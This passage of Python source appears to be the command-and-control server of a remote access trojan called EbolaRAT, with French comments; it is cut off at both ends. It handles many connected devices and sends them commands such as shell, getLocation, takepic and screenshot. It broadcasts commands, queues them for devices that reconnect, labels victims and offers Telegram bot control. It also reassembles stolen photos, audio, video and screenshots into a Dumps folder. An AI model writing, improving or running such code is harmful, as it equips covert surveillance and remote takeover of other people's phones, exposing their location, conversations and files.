        self._stop.set()
        for session in self.manager.list_sessions():
            session.stop()
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass
        # [BOT] attend la fin des boucles pour pouvoir re-bind le port juste apres
        current = threading.current_thread()
        for attr in ("_accept_thread", "_reaper_thread", "_heartbeat_thread"):
            t = getattr(self, attr, None)
            if t is not None and t is not current and t.is_alive():
                try:
                    t.join(timeout=2.0)
                except Exception:
                    pass
            setattr(self, attr, None)
        self.sock = None
        self._emit_event({"type": "server_stopped"})

    # --- boucle d'acceptation ----------------------------------------------
    def _accept_loop(self):
        while not self._stop.is_set():
            try:
                self.sock.settimeout(1.0)
                conn, addr = self.sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            except Exception as e:
                # [FIX] ne pas laisser une exception tuer silencieusement la boucle accept
                print(stdOutput("error") + f"accept() erreur: {e}")
                continue

            # [FIX] plafond sessions concurrentes
            if self.manager.count() >= MAX_SESSIONS:
                print(stdOutput("warning") +
                      f"MAX_SESSIONS ({MAX_SESSIONS}) atteint : refus {addr}")
                try:
                    conn.close()
                except Exception:
                    pass
                continue

            # [FIX] TCP_NODELAY : evite la latence Nagle sur commandes interactives
            try:
                conn.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            except Exception:
                pass
            # [FIX] SO_KEEPALIVE : detecte les clients disparus cote OS (Wi-Fi coupe...)
            try:
                conn.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            except Exception:
                pass
            # [FIX v23] timeout d'ecriture noyau : un client qui ne lit plus
            # (Wi-Fi fige, app gelee) ne bloque pas indefiniment sendall().
            _set_send_timeout(conn, SEND_TIMEOUT)

            try:
                session = ClientSession(conn, addr, self.manager, self)
                session.start()
            except Exception as e:
                # [FIX] si Thread.start() echoue (RuntimeError: can't start new thread),
                # on log et on continue -> evite la mort silencieuse du serveur
                print(stdOutput("error") +
                      f"Echec creation session pour {addr}: {e}")
                try:
                    conn.close()
                except Exception:
                    pass
                continue

    # --- reaper d'inactivite -------------------------------------------------
    def _cleanup_stale_transfers(self, now):
        """[FIX v23] Ferme et supprime les transferts partiels abandonnes."""
        for session in self.manager.list_sessions():
            with session._file_lock:
                stale = [tid for tid, st in session.file_transfers.items()
                         if now - st.get("updated", now) > FILE_TRANSFER_TTL]
                for tid in stale:
                    st = session.file_transfers.pop(tid, None)
                    if not st:
                        continue
                    try:
                        st["fh"].close()
                    except Exception:
                        pass
                    try:
                        os.remove(st["tmp"])
                    except Exception:
                        pass
                    with _PRINT_LOCK:
                        print(stdOutput("warning") +
                              f"Transfert partiel abandonne supprime: {st['tmp']}")

    def _sweep_orphan_parts(self, now):
        """[FIX v23] Supprime les fichiers .<...>.part orphelins trop vieux."""
        try:
            if not os.path.isdir(DUMP_DIR):
                return
            for name in os.listdir(DUMP_DIR):
                if not (name.startswith(".") and name.endswith(".part")):
                    continue
                path = os.path.join(DUMP_DIR, name)
                try:
                    if now - os.path.getmtime(path) > FILE_TRANSFER_TTL:
                        os.remove(path)
                except OSError:
                    pass
        except Exception:
            pass

    def _reaper_loop(self):
        """Ferme periodiquement les sessions sans activite (timeout)."""
        while not self._stop.is_set():
            if self._stop.wait(5.0):
                break
            try:
                now = time.time()
                self._cleanup_stale_transfers(now)
                if now - self._last_part_sweep >= PART_SWEEP_INTERVAL:
                    self._last_part_sweep = now
                    self._sweep_orphan_parts(now)
                for session in self.manager.list_sessions():
                    if not session.is_alive():
                        continue
                    # Un client en attente de handshake est deja borne par HANDSHAKE_TIMEOUT.
                    if now - session.last_activity > self.idle_timeout:
                        with _PRINT_LOCK:
                            print(stdOutput("warning") +
                                  f"Timeout inactivite ({int(self.idle_timeout)}s) : "
                                  f"fermeture session={session.session_id} clientId={session.client_id}")
                        session.stop()
            except Exception as e:
                # [FIX v23] une erreur de nettoyage ne doit pas tuer le reaper
                print(stdOutput("error") + f"Reaper erreur: {e}")

    # --- heartbeat ping/pong -------------------------------------------------
    def _heartbeat_loop(self):
        """[FIX] Envoie un ping periodique aux sessions ACTIVE.

        Le client repond pong ; la reception du pong rafraichit last_activity.
        Si le client ne repond plus, le reaper finira par fermer la session.
        """
        last_ping = 0.0
        while not self._stop.is_set():
            try:
                interval = max(0.1, float(HEARTBEAT_INTERVAL))
                now = time.time()
                if now - last_ping >= interval:
                    for session in self.manager.list_sessions():
                        if session.state == STATE_ACTIVE and session.is_alive():
                            # [FIX v23] isole chaque client : une erreur sur l'un
                            # n'empeche pas les pings des autres.
                            try:
                                session.send_ping()
                            except Exception as e:
                                print(stdOutput("error") +
                                      f"Heartbeat erreur session={session.session_id}: {e}")
                    last_ping = now
            except Exception as e:
                print(stdOutput("error") + f"Heartbeat boucle erreur: {e}")
            # attente reactive (arret rapide) meme si interval est grand
            self._stop.wait(min(1.0, max(0.1, float(HEARTBEAT_INTERVAL))))

    # --- reception de frame -------------------------------------------------
    def on_frame_received(self, session, header, payload):
        self.router.route(session, header, payload)

    def handle_file_chunk(self, session, header, payload):
        """[FIX] Reassemble un fichier envoye en plusieurs frames `file-chunk`.

        Payload JSON : {"id","kind","ext","index","total","data"(base64)}.
        Les morceaux arrivent dans l'ordre sur la socket ; on ecrit au fur et
        a mesure dans Dumps/.<id>.part puis on renomme a la fin. Aucune limite
        de taille cote fichier (seule la taille d'un morceau est bornee).
        """
        try:
            body = json.loads(payload.decode(ENCODING))
            if not isinstance(body, dict):
                return
            tid = re.sub(r"[^A-Za-z0-9_-]", "", str(body.get("id", "")))[:64]
            kind = re.sub(r"[^A-Za-z0-9_-]", "", str(body.get("kind", "File")))[:20] or "File"
            ext = "." + re.sub(r"[^A-Za-z0-9]", "", str(body.get("ext", ".bin")).lstrip("."))[:8]
            total = max(1, int(body.get("total", 1)))
            data = base64.b64decode(body.get("data", ""))
        except Exception as e:
            print(stdOutput("error") + f"file-chunk invalide: {e}")
            return
        if not tid:
            return
        complete = None
        with session._file_lock:
            st = session.file_transfers.get(tid)
            if st is None:
                try:
                    os.makedirs(DUMP_DIR, exist_ok=True)
                    timestr = time.strftime("%Y%m%d-%H%M%S")
                    safe_cid = (session.client_id or "unknown").replace(":", "_")[:36]
                    final_path = os.path.join(
                        DUMP_DIR, f"{kind}_{safe_cid}_{timestr}{ext}")
                    if os.path.exists(final_path):
                        final_path = os.path.join(
                            DUMP_DIR, f"{kind}_{safe_cid}_{timestr}_{tid[:6]}{ext}")
                    # [FIX v23] prefixe sessionId : deux clients ne peuvent plus
                    # ecraser le meme fichier temporaire pour un id identique.
                    tmp_path = os.path.join(
                        DUMP_DIR, f".{session.session_id[:8]}_{tid}.part")
                    fh = open(tmp_path, "wb")
                except OSError as e:
                    print(stdOutput("error") + f"file-chunk ouverture impossible: {e}")
                    return
                st = {"fh": fh, "tmp": tmp_path, "final": final_path,
                      "kind": kind, "received": 0, "total": total, "size": 0,
                      "updated": time.time()}
                session.file_transfers[tid] = st
            try:
                st["fh"].write(data)
                st["fh"].flush()
                st["received"] += 1
                st["size"] += len(data)
                st["updated"] = time.time()
            except Exception as e:
                print(stdOutput("error") + f"file-chunk ecriture impossible: {e}")
                try:
                    st["fh"].close()
                except Exception:
                    pass
                try:
                    os.remove(st["tmp"])
                except Exception:
                    pass
                session.file_transfers.pop(tid, None)
                return
            if st["received"] >= st["total"]:
                try:
                    st["fh"].close()
                except Exception:
                    pass
                try:
                    os.replace(st["tmp"], st["final"])
                except Exception as e:
                    print(stdOutput("error") + f"file-chunk finalisation impossible: {e}")
                    try:
                        os.remove(st["tmp"])
                    except Exception:
                        pass
                    session.file_transfers.pop(tid, None)
                    return
                complete = st
                session.file_transfers.pop(tid, None)
        if complete is not None:
            self._emit_file_saved(session, complete)

    def _emit_file_saved(self, session, st):
        """Affiche/historise la sauvegarde d'un fichier reassemble."""
        kind = st["kind"]
        action_label = {
            "video": "stopvideo-data",
            "audio": "stopaudio-data",
        }.get(kind.lower(), "file")
        txt = f"[{kind.lower()} sauvegarde: {st['final']} ({st['size']} octets)]"
        try:
            session.history.append((time.strftime("%H:%M:%S"), action_label,
                                    txt[:HISTORY_ENTRY_MAX_CHARS]))
        except Exception:
            pass
        with _PRINT_LOCK:
            sys.stdout.write("\r\033[K")
            label = self._label_for_client(session.client_id)
            tag = label or (session.client_id or "?")[:8]
            print(f"[client:{tag}] {action_label}: {txt}")
            sys.stdout.write("\033[1m\033[36mebola@server:~$\033[0m ")
            sys.stdout.flush()
        self._emit_event({
            "type": "file_saved",
            "session": session,
            "action": action_label,
            "kind": kind,
            "path": st["final"],
            "size": st["size"],
            "text": txt,
        })

    def display_client_response(self, session, header, payload):
        """Affiche la reponse d'un client dans le terminal actif du serveur."""
        action = header.get("action", "")
        raw = payload if isinstance(payload, (bytes, bytearray)) else str(payload).encode(ENCODING)

        # [FIX] gestion des payloads binaires (photo, audio, video) : sauvegarde
        # dans Dumps/ au lieu d'afficher du base64 dans la console.
        data_action = action.lower()
        binary_kinds = {
            "takepic-image": ("Image", ".jpg"),
            "image": ("Image", ".jpg"),
            "screenshot-image": ("Screenshot", ".png"),
            "stopaudio-data": ("Audio", ".m4a"),
            "stopvideo-data": ("Video", ".mp4"),
        }
        saved_file = None
        saved_kind = None
        if data_action in binary_kinds:
            kind, ext = binary_kinds[data_action]
            timestr = time.strftime("%Y%m%d-%H%M%S")
            safe_cid = (session.client_id or "unknown").replace(":", "_")[:36]
            filename = os.path.join(DUMP_DIR, f"{kind}_{safe_cid}_{timestr}{ext}")
            txt = ""
            try:
                os.makedirs(DUMP_DIR, exist_ok=True)
                imgdata = base64.b64decode(raw)
                if not imgdata:
                    raise ValueError("payload vide")
                with open(filename, "wb") as f:
                    f.write(imgdata)
                txt = f"[{kind.lower()} sauvegarde: {filename} ({len(imgdata)} octets)]"
                saved_file = filename
                saved_kind = kind
            except (binascii.Error, OSError, ValueError) as e:
                txt = f"[{kind.lower()} recu mais non decodable: {e}]"
        else:
            txt = raw.decode(ENCODING, "ignore")

        # [FIX] historique isole par session
        # [FIX v20] toute erreur d'historique ou d'affichage (encodage console
        # Windows, stdout ferme, caractere exotique...) est capturee : elle ne
        # doit jamais remonter au thread lecteur et fermer la session.
        try:
            session.history.append((time.strftime("%H:%M:%S"), action,
                                    txt[:HISTORY_ENTRY_MAX_CHARS]))
        except Exception:
            pass

        # [FIX] affichage protege par un verrou global
        # Tag court (label si defini, sinon 8 premiers caracteres du clientId) pour
        # rester lisible quand plusieurs clients repondent en meme temps.
        with _PRINT_LOCK:
            try:
                sys.stdout.write("\r\033[K")
                label = self._label_for_client(session.client_id)
                tag = label or (session.client_id or "?")[:8]
                print(f"[client:{tag}] {action}: {txt}")
                sys.stdout.write("\033[1m\033[36mebola@server:~$\033[0m ")
                sys.stdout.flush()
            except Exception:
                pass
        if saved_file:
            self._emit_event({
                "type": "file_saved",
                "session": session,
                "action": action,
                "kind": saved_kind or "File",
                "path": saved_file,
                "size": os.path.getsize(saved_file),
                "text": txt,
            })
        else:
            self._emit_event({
                "type": "response",
                "session": session,
                "action": action,
                "text": txt,
            })

    def show_session_logs(self, session):
        if not session.history:
            print(stdOutput("info") + "Aucun log pour cette session.")
            return
        print(stdOutput("info") +
              f"Historique session={session.session_id} clientId={session.client_id}")
        for ts, action, txt in session.history:
            print(f"[{ts}] {action}: {txt}")

    # --- resolution des references client / labels ---------------------------
    _LABEL_RE = re.compile(r"^[A-Za-z][A-Za-z0-9_-]{0,31}$")

    @staticmethod
    def _ambiguous_msg(kind, matches):
        ids = ", ".join(s.session_id[:8] if kind == "session" else s.client_id[:8]
                        for s in matches)
        return f"Prefixe {kind} ambigu ({len(matches)} correspondances) : {ids}"

    def _ordered_sessions(self):
        return sorted(self.manager.list_sessions(),
                      key=lambda s: (s.seq, s.connected_at, s.session_id))

    def _label_for_client(self, client_id):
        if not client_id:
            return None
        with self._labels_lock:
            for _key, (cid, display) in self._labels.items():
                if cid == client_id:
                    return display
        return None

    def _resolve_target(self, ref):
        """Resout une reference : #index, label, sessionId ou clientId (prefixe unique).

        Retourne (session, message_erreur).
        """
        ref = (ref or "").strip()
        if not ref:
            return None, "Reference vide"
        key = ref.lower()

        with self._labels_lock:
            entry = self._labels.get(key)
        if entry is not None:
            cid, display = entry
            for s in self._ordered_sessions():
                if s.client_id == cid:
                    return s, None
            return None, f"Label '{display}' (clientId={cid}) hors ligne"

        sessions = self._ordered_sessions()
        if ref.isdigit():
            idx = int(ref)
            if 1 <= idx <= len(sessions):
                return sessions[idx - 1], None
            return None, f"Index {idx} hors limites (1..{len(sessions)})"

        sm = self.manager.find_by_session_prefix(ref)
        cm = self.manager.find_by_client_prefix(ref)
        exact = [s for s in sm if s.session_id.lower() == key]
        exact += [s for s in cm if (s.client_id or "").lower() == key]
        unique_exact = {s.session_id: s for s in exact}
        if len(unique_exact) == 1:
            return next(iter(unique_exact.values())), None
        merged = {s.session_id: s for s in sm + cm}
        if len(merged) == 1:
            return next(iter(merged.values())), None
        if len(merged) > 1:
            ids = ", ".join(f"{s.session_id[:8]}/{(s.client_id or '?')[:8]}"
                            for s in merged.values())
            return None, (f"Reference '{ref}' ambigue ({len(merged)} correspondances) : "
                          f"{ids} (allongez le prefixe ou utilisez #/label)")
        return None, f"Aucun client pour '{ref}'"

    def set_active_session(self, session_id):
        # Accepte #index, label, sessionId ou clientId (complet ou prefixe unique)
        session, err = self._resolve_target(session_id)
        if session and session.is_alive():
            with self._active_lock:
                self.active_session = session
                self._active_client_id = session.client_id
            print(stdOutput("success") +
                  f"Terminal actif = sessionId={session.session_id} clientId={session.client_id}")
            return True
        if session is not None:
            print(stdOutput("error") + f"Session inactive: {session.session_id}")
        else:
            print(stdOutput("error") + err)
        return False

    def set_active_by_client(self, client_id):
        matches = self.manager.find_by_client_prefix(client_id)
        if len(matches) == 1:
            return self.set_active_session(matches[0].session_id)
        if len(matches) > 1:
            print(stdOutput("error") + self._ambiguous_msg("client", matches))
        else:
            print(stdOutput("error") + f"Aucune session pour clientId={client_id}")
        return False

    def _resolve_session_arg(self, arg):
        session, err = self._resolve_target(arg)
        if session:
            return session
        print(stdOutput("error") + err)
        return None

    def _resolve_client_arg(self, arg):
        matches = self.manager.find_by_client_prefix(arg)
        if len(matches) == 1:
            return matches[0]
        if len(matches) > 1:
            print(stdOutput("error") + self._ambiguous_msg("client", matches))
        else:
            print(stdOutput("error") + f"Aucun client {arg}")
        return None

    # --- labels utilisateur (lies au clientId, survivent aux reconnexions) ---
    def set_label(self, ref, label):
        label = (label or "").strip().split(None, 1)[0] if (label or "").strip() else ""
        if not self._LABEL_RE.match(label):
            print(stdOutput("error") +
                  "Label invalide (commence par une lettre, lettres/chiffres/_/-, max 32).")
            return False
        session, err = self._resolve_target(ref)
        if session is None:
            print(stdOutput("error") + err)
            return False
        if not session.client_id:
            print(stdOutput("error") + "Session sans clientId.")
            return False
        key = label.lower()
        with self._labels_lock:
            # un seul label par client
            for old_key in [k for k, (cid, _d) in self._labels.items()
                            if cid == session.client_id]:
                self._labels.pop(old_key, None)
            self._labels[key] = (session.client_id, label)
        print(stdOutput("success") +
              f"Label '{label}' -> clientId={session.client_id} (sessionId={session.session_id})")
        return True

    def remove_label(self, label):
        key = (label or "").strip().lower()
        with self._labels_lock:
            entry = self._labels.pop(key, None)
        if entry is None:
            print(stdOutput("error") + f"Label inconnu: {label}")
            return False
        print(stdOutput("success") + f"Label '{entry[1]}' supprime (clientId={entry[0]})")
        return True

    def send_to_active(self, command_str):
        with self._active_lock:
            session = self.active_session
        if session and session.is_alive():
            return session.send_command(command_str)
        print(stdOutput("warning") +
              "Aucun terminal actif. Utilisez 'use <#|label|id>' puis relancez la commande, "
              "ou 'send <ref> <commande>' / '@<ref> <commande>'.")
        return False

    def send_to_ref(self, ref, command_str):
        """Envoie une commande a un client cible SANS changer le terminal actif."""
        session, err = self._resolve_target(ref)
        if session is None:
            print(stdOutput("error") + err)
            return False
        if not session.is_alive():
            print(stdOutput("error") + f"Session inactive: {session.session_id}")
            return False
        tag = self._label_for_client(session.client_id) or (session.client_id or "?")[:8]
        print(stdOutput("info") +
              f"Envoi direct -> [{tag}] ({session.session_id[:8]}): {command_str}")
        return session.send_command(command_str)

    def broadcast_command(self, command_str):
        """Envoie une commande a tous les clients ACTIVE sans changer le terminal actif."""
        sessions = [s for s in self._ordered_sessions()
                    if s.is_alive() and s.state == STATE_ACTIVE]
        if not sessions:
            print(stdOutput("warning") + "Aucun client actif.")
            return 0
        sent = 0
        for s in sessions:
            if s.send_command(command_str):
                sent += 1
        print(stdOutput("info") +
              f"Commande envoyee a {sent}/{len(sessions)} client(s) : {command_str}")
        return sent

    def list_sessions_cli(self):
        sessions = self._ordered_sessions()
        if not sessions:
            print(stdOutput("info") + "Aucun client connecte.")
            return
        with self._active_lock:
            active_id = self.active_session.session_id if self.active_session else None
        print(f"{'#':>3}  {'SessionId':<11}  {'ClientId':<13}  {'Label':<12}  "
              f"{'Modele':<16}  {'IP:Port':<21}  {'Etat':<8}  {'Dern.Act':<8}")
        print("-" * 110)
        for i, s in enumerate(sessions, 1):
            last = time.strftime("%H:%M:%S", time.localtime(s.last_activity))
            addr = f"{s.addr[0]}:{s.addr[1]}"
            label = self._label_for_client(s.client_id) or "-"
            model = str(s.device_info.get("model", "-")) if isinstance(s.device_info, dict) else "-"
            mark = "*" if s.session_id == active_id else " "
            print(f"{mark}{i:>2}  {s.session_id[:11]:<11}  {(s.client_id or '?')[:13]:<13}  "
                  f"{label[:12]:<12}  {model[:16]:<16}  {addr[:21]:<21}  "
                  f"{s.state[:8]:<8}  {last:<8}")
        print(stdOutput("info") +
              "IDs abreges = prefixes uniques. '#' / label / prefixe acceptes par "
              "use, bye, logs, send, @. '*' = terminal actif.")

    # --- API de controle (bot Telegram / pilotage programmatique) -----------
    def session_label(self, session):
        if session is None:
            return None
        return self._label_for_client(getattr(session, "client_id", None))

    def get_active_session(self):
        with self._active_lock:
            s = self.active_session
        if s is not None and s.is_alive():
            return s
        return None

    def snapshot_sessions(self):
        """Liste structuree des sessions pour une interface de pilotage."""
        with self._active_lock:
            active_id = self.active_session.session_id if self.active_session else None
        out = []
        for i, s in enumerate(self._ordered_sessions(), 1):
            label = self._label_for_client(s.client_id)
            model = str(s.device_info.get("model", "-")) if isinstance(s.device_info, dict) else "-"
            out.append({
                "index": i,
                "session": s,
                "session_id": s.session_id,
                "client_id": s.client_id,
                "label": label,
                "model": model,
                "state": s.state,
                "alive": s.is_alive(),
                "is_active": s.session_id == active_id,
                "addr": f"{s.addr[0]}:{s.addr[1]}" if s.addr else "-",
                "connected_at": s.connected_at,
                "last_activity": s.last_activity,
            })
        return out

    def resolve_target_public(self, ref):
        """Resout #index / label / prefixe sessionId ou clientId sans imprimer."""
        return self._resolve_target(ref)

    def control_select(self, ref):
        session, err = self._resolve_target(ref)
        if session is None:
            return False, err or "Reference invalide"
        if not session.is_alive():
            return False, f"Session inactive: {session.session_id[:8]}"
        with self._active_lock:
            self.active_session = session
            self._active_client_id = session.client_id
        return True, session

    def control_send(self, ref, command):
        """Envoie une commande texte (ref None/'active' = terminal actif)."""
        command = "" if command is None else str(command)
        if not command.strip():
            return False, "Commande vide"
        is_active_ref = ref is None or str(ref).strip().lower() in ("", "active")
        # [FIX v21] shell/exit ne sont pas mis en attente (etat shell cote bot)
        no_queue = command.strip().lower() in ("shell", "exit", "bye")
        if is_active_ref:
            session = self.get_active_session()
            if session is None:
                # [FIX v21] client actif connu mais momentanement deconnecte
                # (veille/gelee de la ROM) : on garde la commande pour sa
                # reconnexion au lieu de la perdre.
                if (not no_queue and self._active_client_id and
                        self.queue_pending_command(self._active_client_id, command)):
                    return True, ("Commande mise en attente : le client va se reconnecter "
                                  "et l'executera automatiquement.")
                return False, ("Aucun terminal actif : choisis un client dans "
                               "la liste ou utilise send <ref> <commande>.")
        else:
            session, err = self._resolve_target(str(ref))
            if session is None:
                return False, err or "Client introuvable"
            if not session.is_alive():
                if (not no_queue and session.client_id and
                        self.queue_pending_command(session.client_id, command)):
                    return True, ("Commande mise en attente pour ce client : elle sera "
                                  "envoyee a sa reconnexion.")
                return False, f"Session inactive: {session.session_id[:8]}"
        if session.send_command(command):
            return True, session
        # [FIX v21] echec d'envoi (socket morte) : la commande part en attente.
        cid = session.client_id or self._active_client_id
        if not no_queue and cid and self.queue_pending_command(cid, command):
            return True, ("Commande mise en attente : la session a ete coupee, elle sera "
                          "envoyee a la reconnexion du client.")
        return False, "Echec d'envoi (session deconnectee ?)"

    def control_broadcast(self, command):
        """Envoie une commande a tous les clients ACTIVE. Retourne (sent, total)."""
        command = "" if command is None else str(command)
        if not command.strip():
            return 0, 0
        sessions = [s for s in self._ordered_sessions()
                    if s.is_alive() and s.state == STATE_ACTIVE]
        sent = 0
        for s in sessions:
            if s.send_command(command):
                sent += 1
        return sent, len(sessions)

    def control_label(self, ref, label):
        label = (label or "").strip()
        if not self._LABEL_RE.match(label):
            return False, ("Label invalide (commence par une lettre, "
                           "lettres/chiffres/_/-, max 32).")
        session, err = self._resolve_target(ref)
        if session is None:
            return False, err or "Client introuvable"
        if not session.client_id:
            return False, "Session sans clientId."
        key = label.lower()
        with self._labels_lock:
            for old_key in [k for k, (cid, _d) in self._labels.items()
                            if cid == session.client_id]:
                self._labels.pop(old_key, None)
            self._labels[key] = (session.client_id, label)
        return True, session

    def control_unlabel(self, label):
        key = (label or "").strip().lower()
        with self._labels_lock:
            entry = self._labels.pop(key, None)
        if entry is None:
            return False, f"Label inconnu: {label}"
        return True, f"Label '{entry[1]}' supprime (clientId={entry[0]})"

    def control_disconnect(self, ref):
        session, err = self._resolve_target(ref)
        if session is None:
            return False, err or "Client introuvable"
        sid = session.session_id
        tag = self._label_for_client(session.client_id) or (session.client_id or "?")[:8]
        session.stop()
        return True, f"Client [{tag}] deconnecte (session {sid[:8]})."

    def control_logs(self, ref=None, max_lines=30, max_chars=3500):
        if ref is None or str(ref).strip().lower() in ("", "active"):
            session = self.get_active_session()
            if session is None:
                return False, "Aucun terminal actif."
        else:
            session, err = self._resolve_target(str(ref))
            if session is None:
                return False, err or "Client introuvable"
        try:
            lines = [f"[{ts}] {action}: {txt}"
                     for ts, action, txt in list(session.history)[-max_lines:]]
        except Exception:
            lines = []
        text = "\n".join(lines) if lines else "Aucun historique pour cette session."
        if len(text) > max_chars:
            text = "...\n" + text[-max_chars:]
        return True, text

    # --- stockage / diagnostic ----------------------------------------------
    def storage_status(self):
        """[FIX v23] Occupation de Dumps/ et espace disque libre (pour /status)."""
        files = 0
        size = 0
        try:
            with os.scandir(DUMP_DIR) as it:
                for entry in it:
                    try:
                        if entry.is_file(follow_symlinks=False):
                            files += 1
                            size += entry.stat(follow_symlinks=False).st_size
                    except OSError:
                        continue
        except OSError:
            pass
        free = total = None
        try:
            usage = shutil.disk_usage(DUMP_DIR if os.path.isdir(DUMP_DIR) else ".")
            free, total = usage.free, usage.total
        except OSError:
            pass
        return {
            "dumps_dir": DUMP_DIR,
            "dumps_files": files,
            "dumps_size_bytes": size,
            "disk_free_bytes": free,
            "disk_total_bytes": total,
        }

    # --- boucle CLI serveur -------------------------------------------------
    def cli_loop(self):
        while not self._stop.is_set():
            try:
                cmd = input("\033[1m\033[36mebola@server:~$\033[0m ")
            except EOFError:
                # [FIX] stdin ferme (nohup/systemd/VPS sans terminal, stdin=NUL) :
                # ne pas quitter, garder le serveur actif pour les clients.
                if _stdin_is_console():
                    break
                print(stdOutput("info") +
                      "Entree standard fermee : serveur maintenu actif "
                      "(arret par Ctrl+C / kill).", flush=True)
                while not self._stop.is_set():
                    self._stop.wait(3600)
                break
            except KeyboardInterrupt:
                print()
                continue
            if not cmd.strip():
                continue
            try:
                self.process_cli_command(cmd.strip())
            except SystemExit:
                raise
            except KeyboardInterrupt:
                print()
            except Exception as e:
                # [FIX] une erreur interne de commande CLI ne doit jamais tuer le serveur
                print(stdOutput("error") + f"Erreur interne commande serveur: {e}")
                traceback.print_exc()

    def process_cli_command(self, cmd):
        if cmd.startswith("@"):
            sub = cmd[1:].strip().split(None, 1)
            if len(sub) < 2:
                print(stdOutput("error") +
                      "Usage: @<#|label|sessionId|clientId> <commande>  (sans changer de terminal actif)")
                return
            self.send_to_ref(sub[0], sub[1])
            return

        parts = cmd.split(None, 1)
        verb = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        if verb in ("exit", "quit"):
            print(stdOutput("info") + "Arret du serveur...")
            self.stop()
            sys.exit(0)

        elif verb == "help":
            print(_server_help())

        elif verb in ("sessions", "list", "clients"):
            self.list_sessions_cli()

        elif verb == "use":
            if not arg:
                print(stdOutput("error") +
                      "Usage: use <#|label|sessionId> | use client <clientId>")
                return
            if arg.startswith("client "):
                cid = arg[7:].strip()
                self.set_active_by_client(cid)
            else:
                self.set_active_session(arg.strip())

        elif verb == "send":
            sub = arg.split(None, 1)
            if len(sub) < 2:
                print(stdOutput("error") + "Usage: send <#|label|sessionId|clientId> <commande>")
                return
            self.send_to_ref(sub[0].strip(), sub[1].strip())

        elif verb == "all":
            if not arg.strip():
                print(stdOutput("error") + "Usage: all <commande>  (envoie a tous les clients actifs)")
                return
            self.broadcast_command(arg.strip())

        elif verb == "label":
            sub = arg.split(None, 1)
            if len(sub) < 2:
                print(stdOutput("error") + "Usage: label <#|sessionId|clientId> <nom>")
                return
            self.set_label(sub[0].strip(), sub[1].strip())

        elif verb == "unlabel":
            if not arg.strip():
                print(stdOutput("error") + "Usage: unlabel <nom>")
                return
            self.remove_label(arg.strip())

        elif verb == "bye":
            if not arg:
                print(stdOutput("error") + "Usage: bye <sessionId> | bye client <clientId>")
                return
            if arg.startswith("client "):
                cid = arg[7:].strip()
                session = self._resolve_client_arg(cid)
            else:
                session = self._resolve_session_arg(arg.strip())
            if session:
                session.stop()

        elif verb == "active":
            with self._active_lock:
                s = self.active_session
            if s:
                print(stdOutput("info") +
                      f"Terminal actif: sessionId={s.session_id} clientId={s.client_id} ({s.addr[0]}:{s.addr[1]})")
            else:
                print(stdOutput("info") + "Aucun terminal actif.")

        elif verb == "pending":
            n = self.pending_command_count()
            extra = f" (fichier: {self.pending_file})" if self.pending_file else ""
            print(stdOutput("info") +
                  f"{n} commande(s) en attente de reconnexion (TTL {int(PENDING_COMMAND_TTL)}s){extra}.")

        elif verb == "raw":
            # [FIX] force l'envoi d'une commande reservee (ex: help, clear, exit) au client
            if not arg:
                print(stdOutput("error") + "Usage: raw <commande>  (envoi force au terminal actif)")
                return
            self.send_to_active(arg)

        elif verb == "logs":
            # [FIX] affiche l'historique isole d'une session (ou du terminal actif)
            if not arg or arg.strip() == "active":
                with self._active_lock:
                    s = self.active_session
                if s is None:
                    print(stdOutput("error") +
                          "Usage: logs <#|label|sessionId|active> | logs client <clientId>")
                    return
            elif arg.startswith("client "):
                s = self._resolve_client_arg(arg[7:].strip())
                if s is None:
                    return
            else:
                s, err = self._resolve_target(arg.strip())
                if s is None:
                    print(stdOutput("error") + err)
                    return
            self.show_session_logs(s)

        elif verb == "clear":
            # [FIX] ANSI au lieu de os.system('clear') (pas de fork shell)
            sys.stdout.write("\033[2J\033[H")
            sys.stdout.flush()

        else:
            # [FIX] whitelist inutile supprimee : toute commande inconnue est envoyee
            # au terminal actif (le client decidera si elle est valide)
            self.send_to_active(cmd)


def banner():
    # [FIX] banner ANSI block-art, alignement garanti (ancien ASCII etait decale)
    return """\033[1m\033[91m
  ███████╗██████╗  ██████╗ ██╗      █████╗
  ██╔════╝██╔══██╗██╔═══██╗██║     ██╔══██╗
  █████╗  ██████╔╝██║   ██║██║     ███████║
  ██╔══╝  ██╔══██╗██║   ██║██║     ██╔══██║
  ███████╗██████╔╝╚██████╔╝███████╗██║  ██║
  ╚══════╝╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═╝
                                        \033[93m- MultiClient By stevolkov\033[0m
"""


def _server_help():
    return """
Commandes serveur (mode multiclient):
  sessions                  Liste les clients connectes (numero #, label, modele, etat)
  use <ref>                 Selectionne le terminal actif (#n, label, sessionId ou clientId)
  use client <clientId>     Selectionne un terminal par clientId (prefixe accepte)
  send <ref> <commande>     Envoie une commande a UN client sans changer le terminal actif
  @<ref> <commande>         Raccourci de 'send' (ex: @1 deviceInfo, @phoneB getIP)
  all <commande>            Envoie une commande a TOUS les clients actifs
  label <ref> <nom>         Associe un nom court a un client (persiste aux reconnexions)
  unlabel <nom>             Supprime un label
  bye <ref>                 Deconnecte un client (#n, label, sessionId, prefixe)
  bye client <clientId>     Deconnecte un client par clientId
  active                    Affiche le terminal actuellement actif
  pending                   Nombre de commandes en attente de reconnexion client
  logs <ref>|active         Historique isole d'une session (logs client <clientId> aussi)
  raw <commande>            Force l'envoi d'une commande reservee (help, clear, exit...) au client actif
  clear                     Efface l'ecran
  exit / quit               Arrete le serveur
  <commande>                Envoie la commande au terminal actif (ex: shell, getLocation, deviceInfo...)

<ref> = numero # de 'sessions', label, prefixe unique de sessionId ou de clientId.

Exemple multi-clients (sans interrompre le terminal actif):
  sessions
  label 2 salon
  @salon deviceInfo
  send 3 getIP
  use 1
  shell
  logs salon
  raw help
"""


# ===========================================================================
# Point d'entree standalone (ebolarat.py peut continuer a instancier directement)
# ===========================================================================
if __name__ == "__main__":
    import argparse
    p = argparse.ArgumentParser(description="MultiClient server")
    p.add_argument("--host", default=DEFAULT_HOST)
    p.add_argument("--port", type=int, default=DEFAULT_PORT)
    p.add_argument("--token", default=os.environ.get("EBOLARAT_TOKEN"),
                   help="Shared secret attendu dans hello (defaut: env EBOLARAT_TOKEN)")
    args = p.parse_args()
    srv = MultiClientServer(host=args.host, port=args.port, auth_token=args.token)
    try:
        srv.start()
    except OSError as e:
        print(stdOutput("error") +
